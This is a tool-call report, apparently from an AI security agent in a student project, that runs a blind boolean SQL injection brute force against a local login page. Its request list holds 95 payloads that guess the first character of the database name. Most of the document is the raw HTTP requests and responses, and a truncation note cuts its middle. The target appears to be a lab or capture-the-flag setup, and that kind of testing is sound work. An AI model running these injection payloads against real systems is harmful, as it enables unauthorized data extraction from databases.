# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Call ID**: 3Mpq5EaRgeafcwx6SQdDEWM1vNA
- **Identifier**: sqli_bruteforce_dbname_char1

## Parameters

### Parsed Parameters (YAML)

``````````yaml
body: username={{params(p)}}&password=xAAAAAAAA&submit=submit
concurrent: 8
content-type: application/x-www-form-urlencoded
delay-seconds: 0
form: {}
fuzztag: true
https: auto
keyword: password
max-body-size: 256
max-requests: 130
method: POST
query: {}
redirect-times: 0
runtime_id: b0d5dfdd-d355-40ed-86d6-c733257b21ba
timeout: 10
url: http://127.0.0.1:32827/index.php
variables:
    p:
        - admin' AND ASCII(SUBSTRING(database(),1,1))=32 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=33 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=34 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=35 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=36 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=37 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=38 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=39 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=40 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=41 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=42 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=43 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=44 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=45 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=46 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=47 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=48 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=49 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=50 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=51 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=52 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=53 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=54 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=55 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=56 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=57 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=58 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=59 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=60 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=61 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=62 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=63 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=64 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=65 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=66 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=67 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=68 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=69 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=70 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=71 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=72 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=73 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=74 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=75 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=76 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=77 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=78 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=79 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=80 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=81 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=82 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=83 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=84 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=85 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=86 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=87 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=88 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=89 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=90 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=91 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=92 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=93 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=94 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=95 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=96 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=97 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=98 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=99 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=100 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=101 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=102 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=103 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=104 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=105 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=106 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=107 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=108 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=109 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=110 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=111 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=112 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=113 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=114 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=115 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=116 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=117 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=118 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=119 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=120 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=121 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=122 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=123 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=124 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=125 AND '1'='1
        - admin' AND ASCII(SUBSTRING(database(),1,1))=126 AND '1'='1
``````````

## Execution Result Preview

``````````
RESULT:
{
  "filtered_count": 0,
  "items": [
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 71,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 1,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=32 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=3eh97jkqg7bnf9lhujsv58s21d; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2118066126.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=3eh97jkqg7bnf9lhujsv58s21d; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 65,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 2,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=33 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=hu4pbopjfvs0aqbaq5rl5fftls; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-1196886400.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=hu4pbopjfvs0aqbaq5rl5fftls; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 59,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 3,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=34 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=ti0k79uoa0u9kgvbirrf7pg4fu; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-978172268.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=ti0k79uoa0u9kgvbirrf7pg4fu; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 39,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 4,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=35 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=0546rrir0vie0nij7g3riosu1s; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2770430599.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=0546rrir0vie0nij7g3riosu1s; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 68,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 5,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=36 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=c1vt4gcgr3ur8tms1e1st5tss9; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2964967986.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=c1vt4gcgr3ur8tms1e1st5tss9; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 36,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 6,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=37 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=pjmm8fiba3ndrjdklue0268apv; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-2942501909.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=pjmm8fiba3ndrjdklue0268apv; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 48,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 7,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=38 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=moghclljrlklki31obrkh3hvfe; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3679648382.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=moghclljrlklki31obrkh3hvfe; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 14,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 8,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=39 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=mr1tpjfb9aqet4bvf277un0qvf; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-917652490.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=mr1tpjfb9aqet4bvf277un0qvf; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 37,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 9,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=40 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=ithe6nteecql6q2etpdk02uegq; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4247634239.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=ithe6nteecql6q2etpdk02uegq; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 38,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 10,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=41 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=o4vdatvppbrqpl8s0h5mjd6s75; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nContent-Type: text/html; charset=utf-8\r\nContent-Length: 23\r\n\r\n{\"response\":\"username\"}",
      "response_file": "/home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-4284560056.txt",
      "response_preview": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34 GMT\r\nServer: Apache/2.4.41 (Ubuntu)\r\nSet-Cookie: PHPSESSID=o4vdatvppbrqpl8s0h5mjd6s75; path=/\r\nExpires: Thu, 19 Nov 1981 08:52:00 GMT\r\nCache-Control: no-store, no-cache, must-revalidate\r\nPragma: no-cache\r\nCo",
      "response_received": true,
      "response_size": 339,
      "response_truncated": false,
      "status_code": 200,
      "transport_error": null,
      "url": "http://127.0.0.1:32827/index.php"
    },
    {
      "artifact_error": null,
      "body_size": 23,
      "duration_ms": 34,
      "filter_reason": "",
      "filtered": false,
      "https": false,
      "idx": 11,
      "keyword": "password",
      "keyword_match_count": 0,
      "keyword_matches": [],
      "path": "/index.php",
      "preview_truncated": true,
      "redirect_count": 0,
      "regexp": "",
      "regexp_match_count": 0,
      "regexp_matches": [],
      "regexp_valid": true,
      "request": "POST /index.php HTTP/1.1\r\nHost: 127.0.0.1:32827\r\nUser-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36\r\nContent-Type: application/x-www-form-urlencoded\r\nContent-Length: 99\r\n\r\nusername=admin' AND ASCII(SUBSTRING(database(),1,1))=42 AND '1'='1\u0026password=xAAAAAAAA\u0026submit=submit",
      "request_built": true,
      "request_completed": true,
      "request_sent": true,
      "request_size": 348,
      "request_truncated": false,
      "response": "HTTP/1.1 200 OK\r\nDate: Mon, 30 Nov 2026 16:54:34

... [truncated 81213 tokens, 256144 bytes and 4827 lines from the middle; inspect artifacts (see ARTIFACT: paths)] ...

KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 99

username=admin' AND ASCII(SUBSTRING(database(),1,1))=66 AND '1'='1&password=xAAAAAAAA&submit=submit
Full response: /home/djx/Agent/Graduation project/.yakit-profile/temp/http-response-3586593157.txt
